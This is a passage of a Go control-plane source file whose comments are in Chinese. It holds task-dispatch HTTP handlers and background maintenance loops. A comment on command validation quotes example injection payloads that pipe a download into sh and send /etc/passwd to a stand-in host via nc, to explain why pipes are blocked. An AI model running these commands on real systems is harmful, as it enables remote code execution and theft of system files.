// server_tasks.go 任务相关 HTTP handler 与后台循环。
//
// 从 server.go 拆分而来（按路由域拆分巨型 server.go）。
// 包含任务下发/列表/取消/审批等端点，以及定时调度/归档/租约回收/选主等后台循环，
// 逻辑未做任何修改。
package controlplane

import (
	"context"
	"io"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/Levango7/OpsMesh/internal/controlplane/auditsafe"
	grpcserver "github.com/Levango7/OpsMesh/internal/controlplane/grpc"
	"github.com/Levango7/OpsMesh/internal/controlplane/paginate"

	"github.com/Levango7/OpsMesh/internal/domain"
	"github.com/Levango7/OpsMesh/internal/events"
	"github.com/Levango7/OpsMesh/internal/logx"
	"github.com/Levango7/OpsMesh/internal/proto"
	"github.com/Levango7/OpsMesh/internal/taskvalidate"
)

// sanitizeAuditDetail 是 auditsafe.Detail 的薄包装（TD-87 批 2 第三批：实现已抽到
// internal/controlplane/auditsafe——它此前藏在本文件里却被 6+ 个 handler 文件共 30 处调用，
// 属「共享内核藏在业务文件里」；父包 30 处调用点零改动）。
func sanitizeAuditDetail(s string) string { return auditsafe.Detail(s) }

// hasExternalTaskService 统一任务队列归属：本机地址使用本地 HTTP/store + 内嵌 agent RPC；
// 只有真正独立的 task-svc 才允许 HTTP 代理与“新任务归对侧”门生效。
func (s *Server) hasExternalTaskService() bool {
	return !grpcserver.ShouldEmbedTaskService(s.cfg)
}

// validateCommand 控制面侧命令内容校验（安全加固纵深防御）。
// 与 agent 端 checkShellMetachars 保持一致的元字符拦截策略，在控制面侧提前拦截，
// 避免恶意命令进入任务队列后被 agent 拉取执行（即使 agent 端校验被绕过或未启用白名单）。
//
// 校验项：
//   - 非空（调用方应已校验，此处兜底）。
//   - 长度 <= maxCommandLen（4096），防超长命令撑爆存储/日志或携带二进制载荷。
//   - 不含危险 shell 元字符：换行符 \n \r、分号 ;、命令替换 $() `、单个 &（后台执行）、
//     管道符 |（安全加固：拦截管道符防 `curl evil/x | sh` 这类管道注入）。
//   - 允许的合法模式：&&（命令链接符，第 81 行特殊处理）、>& / &>（重定向操作符）。
//
// 安全考量（管道符拦截）：
//   - 原实现注释明写"管道符 | 暂不拦截"，导致 `curl evil/x | sh`、`cat /etc/passwd | nc evil 1234`
//     等管道注入载荷可过校验。管道符是 shell 注入高频载体，控制面侧应默认拦截。
//   - 合法运维场景极少需要在单条任务命令中使用管道（如需复合命令应拆分为多任务）；
//     注意 P0-6 后脚本执行路径（handleScriptExecute）同样经本函数校验，脚本内容不是
//     绕过通道——如确有复合命令需求，应由部署方按需放开 agent 端 shell 白名单并拆分任务。
//   - && 保留允许：作为合法命令链接符已在下方特殊处理（与 agent 端策略一致），
//     且 && 短路语义不引入任意命令执行（左侧失败则右侧不执行，无管道的数据流注入风险）。
//
// 注意：这是纵深防御的第一道闸（控制面侧），不替代 agent 端 checkShellMetachars。
// 两端均拦截可降低单点绕过风险：控制面被攻陷时 agent 端兜底，agent 端有 bug 时控制面侧兜底。
func validateCommand(command string) error {
	return taskvalidate.ValidateCommand(command)
}

// handleCreateTask 处理 POST /api/v1/tasks：内部下发入口。
// 请求体：{ "agentID": "...", "type": "shell", "command": "...", "tenantID": "可选" }
// 租户隔离：任务只能下发给本租户（网关注入）的 agent；缺失则按 body.tenantID 兜底。
func (s *Server) handleCreateTask(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		paginate.JSONError(w, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	// 联邦入站验签：带转发标记的请求必须验签，防跨不可信网段伪造租户身份。
	if err := s.verifyFederationRequest(r); err != nil {
		paginate.WriteJSON(w, http.StatusUnauthorized, map[string]string{"error": err.Error()})
		return
	}
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:write"); !ok {
		return
	}
	// 切流（TD-60 方案 C）：TASK_SVC_OWNS_NEW_TASKS=true（且 task 总闸开启）表示
	// 「新任务归 task-svc 持有」。此时本地建任务会与该声明矛盾——任务建在被切走的
	// 一侧，agent 从对侧拉不到、状态也查不着，且**无任何报错**。
	// 故明确拒绝并指引去该侧，而不是静默建在本地。判据与 auth 域
	// auth_users.go 的 OwnsNewAccounts 完全同构（见 cutover.Router.RouteTaskCreate）。
	if s.hasExternalTaskService() && s.cutoverRouter != nil && s.cutoverRouter.RouteTaskCreate() {
		paginate.WriteJSON(w, http.StatusConflict, map[string]string{
			"error": "new tasks are owned by task-svc (TASK_SVC_OWNS_NEW_TASKS=true); create it on the task-svc side",
		})
		return
	}
	var body struct {
		AgentID          string `json:"agentID"`
		Type             string `json:"type"`
		Command          string `json:"command"`
		Content          string `json:"content"`
		Path             string `json:"path"`
		TenantID         string `json:"tenantID"`
		Schedule         string `json:"schedule"`         // F4 可选：5 字段 cron，设定则成为模板任务（周期派生实例）
		ApprovalRequired bool   `json:"approvalRequired"` // 修复 10：高风险任务需审批后才可执行
		MaxRetries       *int   `json:"maxRetries"`       // F2 可选：单任务重试上限覆盖（nil=用全局默认）
		Priority         *int   `json:"priority"`         // Wave 4-B：任务优先级 0-10，数字越大越优先
		IdempotencyKey   string `json:"idempotencyKey"`   // Wave 4-B：幂等键，按 (tenantID, key) 去重
		StatusMachine    string `json:"statusMachine"`    // Wave 4-B：显式状态机枚举值
	}
	if err := decodeJSONBody(w, r, &body); err != nil {
		paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
		return
	}
	if body.Type == "" {
		body.Type = "shell"
	}
	// command 仅对 shell/service 必填；file 任务的执行依赖 path/content，
	// 不应被「shell 命令必填」误伤（TasksView 表单允许 file 类型 command 为空）。
	if body.AgentID == "" || (body.Type != "file" && body.Command == "") {
		paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": "agentID and command are required"})
		return
	}
	// 安全加固纵深防御：控制面侧命令内容校验。
	// 仅对 shell 类型任务校验 command（file 类型任务的 command 字段无 shell 语义）。
	// 与 agent 端 checkShellMetachars 保持一致的元字符拦截策略，在控制面侧提前拦截，
	// 避免恶意命令进入任务队列。校验失败返回 400 Bad Request。
	if body.Type == "shell" {
		if err := validateCommand(body.Command); err != nil {
			paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": "command validation failed: " + err.Error()})
			return
		}
	}
	// 认证防御：强制使用头中的租户 ID，忽略 body 中的 tenantID，防 body 覆盖头租户越权。
	// 统一走 requireTenantAgent 防线（P0-6 多租户隔离）。
	targetTenant := actx.TenantID
	if _, ok := s.requireTenantAgent(w, body.AgentID, actx.TenantID); !ok {
		return
	}
	// Wave 4-B：优先级范围校验（0-10）。
	priority := 0
	if body.Priority != nil {
		priority = *body.Priority
		if priority < 0 || priority > 10 {
			paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": "priority must be in range 0-10"})
			return
		}
	}
	// Wave 4-B：StatusMachine 若设置，必须是已知枚举值。
	if body.StatusMachine != "" {
		switch body.StatusMachine {
		case "pending", "claimed", "running", "done", "failed", "cancelled", "blocked", "pending_approval", "rejected", "dead_letter":
		default:
			paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": "invalid statusMachine: " + body.StatusMachine})
			return
		}
	}
	// F2 失败重试上限随任务下发（store 层按策略重入队/死信）。
	// 单任务可经 body.maxRetries 覆盖（如测试用 0 即一次失败进死信）；nil 用全局默认。
	maxRetries := s.cfg.TaskMaxRetries
	if body.MaxRetries != nil {
		maxRetries = *body.MaxRetries
		if maxRetries < 0 {
			maxRetries = 0
		}
	}
	// Quota gate: reject creation when tenant concurrent (non-terminal) task count reaches limit.
	if s.quotaMgr != nil {
		if err := s.quotaMgr.CheckTask(actx.TenantID); err != nil {
			paginate.WriteJSON(w, http.StatusTooManyRequests, map[string]string{"error": err.Error()})
			return
		}
	}
	var (
		task *proto.Task
		err  error
	)
	isExisting := false
	// Wave 4-B 幂等：IdempotencyKey 设置时走 CreateTaskWithIdempotency，且已存在的 key
	// 返回现有任务（200 而非 201）。
	if body.IdempotencyKey != "" {
		if existing := s.store.GetTaskByIdempotencyKey(r.Context(), targetTenant, body.IdempotencyKey); existing != nil {
			task = existing
			isExisting = true
		} else {
			task, err = s.store.CreateTaskWithIdempotency(r.Context(), &proto.Task{
				AgentID:          body.AgentID,
				TenantID:         targetTenant,
				Type:             body.Type,
				Command:          body.Command,
				Content:          body.Content,
				Path:             body.Path,
				Schedule:         body.Schedule, // F4 模板任务（cron）随创建下传
				MaxRetries:       maxRetries,
				ApprovalRequired: s.taskApprovalRequired(body.ApprovalRequired), // 修复 10 + 生产模式强制审批，客户端只能升不能降
				Priority:         priority,
				IdempotencyKey:   body.IdempotencyKey,
				StatusMachine:    body.StatusMachine,
			})
		}
	} else {
		task, err = s.store.CreateTask(r.Context(), &proto.Task{
			AgentID:          body.AgentID,
			TenantID:         targetTenant,
			Type:             body.Type,
			Command:          body.Command,
			Content:          body.Content,
			Path:             body.Path,
			Schedule:         body.Schedule, // F4 模板任务（cron）随创建下传
			MaxRetries:       maxRetries,
			ApprovalRequired: s.taskApprovalRequired(body.ApprovalRequired), // 修复 10 + 生产模式强制审批，客户端只能升不能降
			Priority:         priority,
			StatusMachine:    body.StatusMachine,
		})
	}
	// Wave 4-B 幂等命中：返回现有任务，状态码 200（而非 201）。
	if isExisting {
		paginate.WriteJSON(w, http.StatusOK, task)
		return
	}
	if err != nil {
		// 缺口 3：任务没落库 = 不会被执行，不能返回 201 让调用方拿着不存在的
		// taskID 轮询结果（此前的假成功会让失败只在 storefail 日志里露一面）。
		writeInternalError(r.Context(), w, "create_task", err)
		return
	}
	// 携带 ctx 的 trace_id，使审计日志与链路追踪关联。
	s.audit(r.Context(), &proto.AuditEvent{
		TenantID: targetTenant,
		UserID:   actx.UserID,
		Action:   "create_task",
		Target:   task.TaskID,
		Detail:   sanitizeAuditDetail(body.Command),
	})
	// 事件总线+ 队列深度观测。
	if s.bus != nil {
		s.bus.Publish(r.Context(), events.Event{
			TenantID: targetTenant, UserID: actx.UserID,
			Action: "create_task", Target: task.TaskID, Detail: sanitizeAuditDetail(body.Command), Level: events.LevelInfo,
		})
	}
	if s.metrics != nil {
		s.metrics.SetQueueDepth(s.store.PendingDepth(r.Context()))
	}
	// SSE：通知前端新任务已创建（前端任务表追加一行 pending）
	// 租户隔离：携带 targetTenant，仅同租户订阅者收到。
	// 携带 ctx 的 trace_id，使 SSE 事件与链路追踪关联。
	s.publishEvent(r.Context(), "task_status", targetTenant, map[string]string{
		"taskID":  task.TaskID,
		"status":  task.Status,
		"agentID": body.AgentID,
	})
	paginate.WriteJSON(w, http.StatusCreated, task)
}

// handleListTasks 统一处理 /api/v1/tasks：
//   - GET：列出任务（租户隔离 + 可选 ?status= 过滤 + 修复 3 分页），经 domain 防腐层对外暴露领域模型。
//   - POST：下发给指定 agent（逻辑复用 handleCreateTask，内部下发入口）。
func (s *Server) handleListTasks(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodPost {
		s.handleCreateTask(w, r)
		return
	}
	if r.Method != http.MethodGet {
		paginate.JSONError(w, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:read"); !ok {
		return
	}
	status := r.URL.Query().Get("status")
	tasks := s.store.AllTasks(r.Context(), actx.TenantID)
	out := make([]*domain.Task, 0, len(tasks))
	for _, t := range tasks {
		if status != "" && t.Status != status {
			continue
		}
		out = append(out, domain.TaskFromProto(t))
	}
	// 修复 3：分页（向后兼容：不传 page 返回全量）。
	// 审计整改批次26：全量模式加硬上限 2000，防单请求拉全表；
	// 截断时用 X-Truncated / X-Total-Count 响应头如实告知。
	const maxUnpagedTasks = 2000
	// B1：非空 page/pageSize 必须是合法整数，否则 400（不静默回退默认值）。
	// 保留既有行为：page 缺省 + pageSize 存在 => page=0 裸数组。
	q := r.URL.Query()
	for _, key := range []string{"page", "pageSize"} {
		if v := q.Get(key); v != "" {
			if _, err := strconv.Atoi(v); err != nil {
				paginate.JSONError(w, http.StatusBadRequest, "invalid page/pageSize")
				return
			}
		}
	}
	page, pageSize := paginate.ParsePagination(q)
	if page == 0 {
		if len(out) > maxUnpagedTasks {
			w.Header().Set("X-Truncated", "true")
			w.Header().Set("X-Total-Count", strconv.Itoa(len(out)))
			out = out[:maxUnpagedTasks]
		}
		paginate.WriteJSON(w, http.StatusOK, out)
		return
	}
	total := len(out)
	start := (page - 1) * pageSize
	if start >= total {
		start = total
	}
	end := start + pageSize
	if end > total {
		end = total
	}
	paginate.WriteJSON(w, http.StatusOK, paginate.PaginateResult{
		Data: out[start:end], Total: total, Page: page, PageSize: pageSize, HasMore: end < total,
	})
}

// scheduleLoop 周期性评估模板任务（F4 定时/周期调度）：每 30s 调一次
// reg.FireDueSchedules(now)，对到点（cron 匹配且本分钟未触发）的模板派生 pending 实例。
// ctx 取消即退出。
func (s *Server) scheduleLoop(ctx context.Context) {
	ticker := time.NewTicker(30 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			leader := s.store.IsLeader(ctx)
			s.recordLeaderGate("schedule", leader)
			if !leader {
				continue // 非 leader 不派生，避免多副本重复派生定时实例
			}
			n := s.store.FireDueSchedules(ctx, time.Now())
			if s.metrics != nil {
				s.metrics.AddScheduleDerived(n) // 定时派生停摆在监控面可见（审计指标缺口）
			}
			if n > 0 {
				logx.Info(ctx, "定时任务派生", "fired", n)
			}
		}
	}
}

// archiveLoop F5 离线超龄自动归档：每 60s 由 leader 扫描最后心跳早于
// ArchiveAgeMin 的 agent 对应设备（或孤儿设备），批量标记 retired。
// 仅 leader 执行（归档属协调任务，避免多副本重复归档）。
func (s *Server) archiveLoop(ctx context.Context) {
	if s.cfg.ArchiveAgeMin <= 0 {
		return // 关闭自动归档（仅手动 DELETE 退役）
	}
	ticker := time.NewTicker(60 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			leader := s.store.IsLeader(ctx)
			s.recordLeaderGate("archive", leader)
			if !leader {
				continue
			}
			n := s.store.RetireStaleDevices(ctx, time.Duration(s.cfg.ArchiveAgeMin)*time.Minute)
			if n > 0 {
				logx.Info(ctx, "离线设备自动归档", "archived", n)
			}
			if tc := s.store.CleanupTokens(ctx, 1000); tc > 0 {
				logx.Info(ctx, "过期 install token 清理", "cleaned", tc)
			}
		}
	}
}

// auditMaintenanceLoop P1-3 审计维护（仅 leader，每 60s）：归档超龄审计行 + 哈希链自检。
// 与 archiveLoop 分开：审计保留策略（AuditRetentionDays）与设备归档（ArchiveAgeMin）
// 是两条独立开关，任一方关闭不应连带停掉另一方。
func (s *Server) auditMaintenanceLoop(ctx context.Context) {
	ticker := time.NewTicker(60 * time.Second)
	defer ticker.Stop()
	// 启动后先等选主完成，再跑首轮：让自检指标（opsmesh_audit_chain_ok）尽早可见。
	select {
	case <-ctx.Done():
		return
	case <-time.After(10 * time.Second):
	}
	for {
		leader := s.store.IsLeader(ctx)
		s.recordLeaderGate("audit", leader)
		if leader {
			s.runAuditMaintenance(ctx)
		}
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
		}
	}
}

// runAuditMaintenance 执行一次审计维护：归档 + 链自检（仅 leader 调用）。
func (s *Server) runAuditMaintenance(ctx context.Context) {
	// 1) 归档：把超过 AuditRetentionDays 的在线行搬入 audit_log_archive（0=永久保留）。
	if n, err := s.store.ArchiveAuditLog(ctx, s.cfg.AuditRetentionDays, 500); err != nil {
		logx.Warn(ctx, "审计日志归档失败", "err", err)
	} else if n > 0 {
		logx.Info(ctx, "审计日志归档", "archived", n, "retain_days", s.cfg.AuditRetentionDays)
	}
	// 2) 链自检（平台级，tenant 为空）：结果写入指标；发现不一致时高声告警。
	res, err := s.store.VerifyAuditChain(ctx, "", 1000)
	if err != nil {
		logx.Warn(ctx, "审计链自检失败", "err", err)
		return
	}
	if s.metrics != nil {
		s.metrics.SetAuditChainStatus(res.OK, res.Checked, res.Supported)
	}
	if !res.Supported {
		logx.Info(ctx, "审计链自检跳过（当前存储后端不提供链式校验）", "note", res.Note)
		return
	}
	if !res.OK {
		logx.Error(ctx, "审计链完整性校验发现不一致（疑似篡改或行被删除）", nil,
			"first_bad_id", res.FirstBadID, "reason", res.Reason, "checked", res.Checked)
	}
}

// reclaimLoop 周期性复位超期 running 任务（任务必达）：agent 领取后超过租约租期仍未
// 上报结果，视为失联，复位 pending 重新进入调度队列。ctx 取消即退出。
func (s *Server) reclaimLoop(ctx context.Context) {
	ticker := time.NewTicker(30 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			leader := s.store.IsLeader(ctx)
			s.recordLeaderGate("reclaim", leader)
			if !leader {
				continue // 非 leader 不回收，避免多副本重复复位 running 任务
			}
			n := s.store.ReclaimStaleTasks(ctx, time.Duration(s.cfg.TaskLeaseSec)*time.Second)
			if s.metrics != nil {
				s.metrics.AddTaskReclaimed(n) // 任务卡死被回收在监控面可见（审计指标缺口）
			}
			if n > 0 {
				logx.Info(ctx, "任务租约回收", "reclaimed", n)
			}
			// P2-1：顺带清理终态 batch/canary，防止内存索引无界增长。
			// 终态+36h 兜底删除，进行中批次不被误删。
			s.batches.cleanupDoneBatches()
			// P2-2：顺带清理过期 refresh token（登录防爆破 + 内存/DB 容量）。
			if n := s.store.CleanupRefreshTokens(ctx); n > 0 {
				logx.Info(ctx, "refresh token 过期清理", "cleaned", n)
			}
		}
	}
}

// handleBatchCreateTasks 处理 POST /api/v1/tasks/batch：向多台 agent 批量下发同一任务模板（危点闭环）。
// 请求体：{ "targets":["a1","a2"], "type","command","content","path","tenantID" }
// 逐台 CreateTask（复用租户隔离校验与审计）；返回已创建任务 ID 与逐台失败条目。
func (s *Server) handleBatchCreateTasks(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		paginate.JSONError(w, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:write"); !ok {
		return
	}
	// 切流（TD-60 方案 C）：与 handleCreateTask 同判据——TASK_SVC_OWNS_NEW_TASKS
	// 为 true 且 task 总闸开启时，批量下发同样拒绝本地建号并指引去 task-svc 侧。
	// 批量下发的**影响面比单建更大**，更不该静默建在被切走的一侧。
	if s.hasExternalTaskService() && s.cutoverRouter != nil && s.cutoverRouter.RouteTaskCreate() {
		paginate.WriteJSON(w, http.StatusConflict, map[string]string{
			"error": "new tasks are owned by task-svc (TASK_SVC_OWNS_NEW_TASKS=true); create it on the task-svc side",
		})
		return
	}
	var body struct {
		Targets          []string `json:"targets"`
		Type             string   `json:"type"`
		Command          string   `json:"command"`
		Content          string   `json:"content"`
		Path             string   `json:"path"`
		TenantID         string   `json:"tenantID"`
		Schedule         string   `json:"schedule"`         // F4 可选：批量下发的任务模板也支持 cron
		ApprovalRequired bool     `json:"approvalRequired"` // 修复 10：批量下发也支持审批
	}
	if err := decodeJSONBody(w, r, &body); err != nil {
		paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
		return
	}
	if len(body.Targets) == 0 {
		paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": "targets is required (non-empty)"})
		return
	}
	if body.Command == "" {
		paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": "command is required"})
		return
	}
	if body.Type == "" {
		body.Type = "shell"
	}
	// 安全加固纵深防御：控制面侧命令内容校验（与 handleCreateTask 一致）。
	// 批量下发影响面更大，更应在控制面侧提前拦截恶意命令。
	if body.Type == "shell" {
		if err := validateCommand(body.Command); err != nil {
			paginate.WriteJSON(w, http.StatusBadRequest, map[string]string{"error": "command validation failed: " + err.Error()})
			return
		}
	}
	// Quota gate (batch): single check for the whole batch — quota is on concurrent tasks.
	if s.quotaMgr != nil {
		if err := s.quotaMgr.CheckTask(actx.TenantID); err != nil {
			paginate.WriteJSON(w, http.StatusTooManyRequests, map[string]string{"error": err.Error()})
			return
		}
	}
	// 认证防御：强制使用头中的租户 ID，忽略 body 中的 tenantID，防 body 覆盖头租户越权。
	targetTenant := actx.TenantID
	created := make([]string, 0, len(body.Targets))
	type fail struct {
		Target string `json:"target"`
		Error  string `json:"error"`
	}
	fails := make([]fail, 0)
	for _, tid := range body.Targets {
		agent, reason := s.resolveBatchTarget(tid, targetTenant)
		if agent == nil {
			fails = append(fails, fail{Target: tid, Error: reason})
			continue
		}
		task, err := s.store.CreateTask(r.Context(), &proto.Task{
			AgentID:          agent.AgentID,
			TenantID:         targetTenant,
			Type:             body.Type,
			Command:          body.Command,
			Content:          body.Content,
			Path:             body.Path,
			Schedule:         body.Schedule,                                 // F4 批量模板也支持 cron
			MaxRetries:       s.cfg.TaskMaxRetries,                          // F2 批量下发同样带重试上限
			ApprovalRequired: s.taskApprovalRequired(body.ApprovalRequired), // 修复 10 + 生产模式强制审批
		})
		if err != nil {
			// 缺口 3：批量下发按目标逐项报 created/fails——这台没落库就进 fails，
			// 不进 created（不能把不存在的 taskID 报成已创建）。
			fails = append(fails, fail{Target: tid, Error: "create task failed: " + err.Error()})
			continue
		}
		// 携带 ctx 的 trace_id，使审计日志与链路追踪关联。
		s.audit(r.Context(), &proto.AuditEvent{
			TenantID: targetTenant,
			UserID:   actx.UserID,
			Action:   "create_task",
			Target:   task.TaskID,
			Detail:   sanitizeAuditDetail("batch:" + body.Command),
		})
		if s.bus != nil {
			s.bus.Publish(r.Context(), events.Event{
				TenantID: targetTenant, UserID: actx.UserID,
				Action: "create_task", Target: task.TaskID, Detail: sanitizeAuditDetail("batch:" + body.Command), Level: events.LevelInfo,
			})
		}
		created = append(created, task.TaskID)
		// SSE：批量下发也逐条推送 task_status（前端实时追加任务行）
		// 租户隔离：携带 targetTenant，仅同租户订阅者收到。
		// 携带 ctx 的 trace_id，使 SSE 事件与链路追踪关联。
		s.publishEvent(r.Context(), "task_status", targetTenant, map[string]string{
			"taskID":  task.TaskID,
			"status":  task.Status,
			"agentID": agent.AgentID,
		})
	}
	if s.metrics != nil {
		s.metrics.SetQueueDepth(s.store.PendingDepth(r.Context()))
	}
	paginate.WriteJSON(w, http.StatusCreated, map[string]interface{}{
		"count":   len(created),
		"created": created,
		"errors":  fails,
	})
}

// writeMethodNotAllowed 写 405 并声明该子资源支持的方法集合（Allow 头）。
//
// 各路径分派器（tasks/devices/alerts/users）共用：「路径存在但动词用错」必须是
// 405 Method Not Allowed（可据此发现调用方拼错方法），不能与「路径不存在」的
// 404 混为一谈——前端/脚本据 404 判"资源没了"会做出错误处置。
func writeMethodNotAllowed(w http.ResponseWriter, allow string) {
	w.Header().Set("Allow", allow)
	paginate.WriteJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "method not allowed"})
}

// taskSubResourceAllow 返回 /api/v1/tasks/{id}[/action] 已识别子资源支持的动词
// （Allow 头用）；返回空串表示子路径不是已识别动作（调用方应回 404）。
// 与 handleTaskRouting 的分支一一对应，改分支须同步改这里。
func taskSubResourceAllow(parts []string) string {
	if len(parts) == 1 {
		return http.MethodGet // GET /api/v1/tasks/{id}：任务详情
	}
	if len(parts) != 2 {
		return ""
	}
	switch parts[1] {
	case "cancel", "approve", "reject", "retry":
		return http.MethodPost
	case "result":
		return http.MethodGet
	case "dead-letter":
		return http.MethodDelete
	}
	return ""
}

// handleTaskRouting 统一分派 /api/v1/tasks/{id}/... 子路径：
//   - GET  /api/v1/tasks/{id}：任务详情（含执行输出，2026-10-21 修复）
//   - POST /api/v1/tasks/{id}/cancel：取消任务（F3）
//   - GET  /api/v1/tasks/{id}/result：查询单条执行结果（A5/F7）
//   - POST /api/v1/tasks/{id}/approve：审批通过任务（修复 10）
//   - POST /api/v1/tasks/{id}/reject：审批拒绝任务（修复 10）
//   - POST /api/v1/tasks/{id}/retry：重新入队死信任务（Wave 4-D DLQ）
//   - DELETE /api/v1/tasks/{id}/dead-letter：移除死信任务（Wave 4-D DLQ）
func (s *Server) handleTaskRouting(w http.ResponseWriter, r *http.Request) {
	idAndRest := strings.TrimPrefix(r.URL.Path, "/api/v1/tasks/")
	parts := strings.SplitN(idAndRest, "/", 2)
	id := parts[0]
	if id == "" {
		paginate.JSONError(w, http.StatusBadRequest, "task id required")
		return
	}
	switch {
	case len(parts) == 1 && r.Method == http.MethodGet:
		s.handleTaskDetail(w, r, id)
	case len(parts) == 2 && parts[1] == "cancel" && r.Method == http.MethodPost:
		s.handleCancelTask(w, r, id)
	case len(parts) == 2 && parts[1] == "result" && r.Method == http.MethodGet:
		s.handleTaskResult(w, r, id)
	case len(parts) == 2 && parts[1] == "approve" && r.Method == http.MethodPost:
		s.handleApproveTask(w, r, id)
	case len(parts) == 2 && parts[1] == "reject" && r.Method == http.MethodPost:
		s.handleRejectTask(w, r, id)
	case len(parts) == 2 && parts[1] == "retry" && r.Method == http.MethodPost:
		s.handleRetryDeadLetterTask(w, r, id)
	case len(parts) == 2 && parts[1] == "dead-letter" && r.Method == http.MethodDelete:
		s.handlePurgeDeadLetterTask(w, r, id)
	default:
		// 已知子资源 + 不支持的方法 → 405 + Allow；真正未知的子路径仍 404。
		if allow := taskSubResourceAllow(parts); allow != "" {
			writeMethodNotAllowed(w, allow)
			return
		}
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "not found", "path": r.URL.Path})
	}
}

// taskDetailResponse GET /api/v1/tasks/{id} 的响应体。
//
// 契约来源：web/enterprise/src/api/task.js 的注释头
// 「GET /api/v1/tasks/{taskID} → 200 {taskID, status, output, ...}」，
// 消费方 OSOptimizeView.vue / MiddlewareDeployView.vue 每 3s 轮询，
// 取 task.status（判终态）与 task.output（展示执行日志）。
//
// status 的两套词汇：存储层用 done/failed/cancelled，前端契约用 completed/failed
// （见 src/i18n/locales/*/ops.json 的 taskStatus 只有 pending/running/completed/failed）。
// 这里把 done 归一为 completed，原始值另存 rawStatus——既满足前端契约又不丢信息。
type taskDetailResponse struct {
	TaskID     string    `json:"taskID"`
	AgentID    string    `json:"agentID"`
	Type       string    `json:"type"`
	Command    string    `json:"command"`
	Status     string    `json:"status"`    // 前端契约：done → completed
	RawStatus  string    `json:"rawStatus"` // 存储层原始状态（pending/running/done/failed/cancelled）
	Output     string    `json:"output"`    // stdout+stderr 拼接（前端展示用）
	Stdout     string    `json:"stdout"`
	Stderr     string    `json:"stderr"`
	ExitCode   int       `json:"exitCode"`
	DurationMs int64     `json:"durationMs"`
	ClaimedBy  string    `json:"claimedBy"`
	ClaimedAt  time.Time `json:"claimedAt"`
	CreatedAt  time.Time `json:"createdAt"`
	RetryCount int       `json:"retryCount"`
	DeadLetter bool      `json:"deadLetter"`
}

// normalizeTaskStatus 把存储层状态映射到前端契约词汇。
// 只改 done → completed，其余（pending/running/failed/cancelled/空）原样透传。
func normalizeTaskStatus(status string) string {
	if status == "done" {
		return "completed"
	}
	return status
}

// handleTaskDetail 处理 GET /api/v1/tasks/{id}：返回单条任务详情（含执行输出）。
//
// 为什么需要（2026-10-21 修复）：此前 handleTaskRouting 只分派 {id}/cancel|result|
// approve|reject|retry|dead-letter，裸 GET /api/v1/tasks/{id} 恒 404。前端
// OSOptimizeView.vue / MiddlewareDeployView.vue 的执行日志轮询（getTaskDetail）
// 把 404 当异常吞掉 → 轮询 40 次后只报「poll timeout」，OS 优化/中间件部署的
// 执行输出**永远不显示**。
//
// 租户隔离：任务不存在或不属于当前租户一律 404（不泄露他租户任务是否存在）。
func (s *Server) handleTaskDetail(w http.ResponseWriter, r *http.Request, id string) {
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:read"); !ok {
		return
	}
	t := s.store.TaskByID(r.Context(), id)
	if t == nil {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "task not found"})
		return
	}
	if actx.TenantID != "" && t.TenantID != actx.TenantID {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "task not found"})
		return
	}
	resp := taskDetailResponse{
		TaskID:     t.TaskID,
		AgentID:    t.AgentID,
		Type:       t.Type,
		Command:    t.Command,
		Status:     normalizeTaskStatus(t.Status),
		RawStatus:  t.Status,
		ClaimedBy:  t.ClaimedBy,
		ClaimedAt:  t.ClaimedAt,
		CreatedAt:  t.CreatedAt,
		RetryCount: t.RetryCount,
		DeadLetter: t.DeadLetter,
	}
	// 执行输出：agent 上报结果后才有；未上报时 output 为空串（前端显示空日志，不报错）。
	if res := s.store.TaskResult(r.Context(), id); res != nil {
		resp.Stdout = res.Stdout
		resp.Stderr = res.Stderr
		resp.ExitCode = res.ExitCode
		resp.DurationMs = res.DurationMs
		resp.Output = res.Stdout + res.Stderr
	}
	paginate.WriteJSON(w, http.StatusOK, resp)
}

// handleCancelTask 处理 POST /api/v1/tasks/{id}/cancel：取消 pending/running 任务（F3）。
// 租户隔离：requireAuth 时强制用网关注入租户，禁止越权取消他租户任务。
func (s *Server) handleCancelTask(w http.ResponseWriter, r *http.Request, id string) {
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:cancel"); !ok {
		return
	}
	tenant := actx.TenantID
	ok = s.store.CancelTask(r.Context(), id, tenant)
	if !ok {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "task not cancellable (not found / not pending|running / tenant mismatch)"})
		return
	}
	// 携带 ctx 的 trace_id，使审计日志与链路追踪关联。
	s.audit(r.Context(), &proto.AuditEvent{
		TenantID: tenant, UserID: actx.UserID, Action: "cancel_task", Target: id, Detail: "cancelled via HTTP",
	})
	if s.bus != nil {
		s.bus.Publish(r.Context(), events.Event{
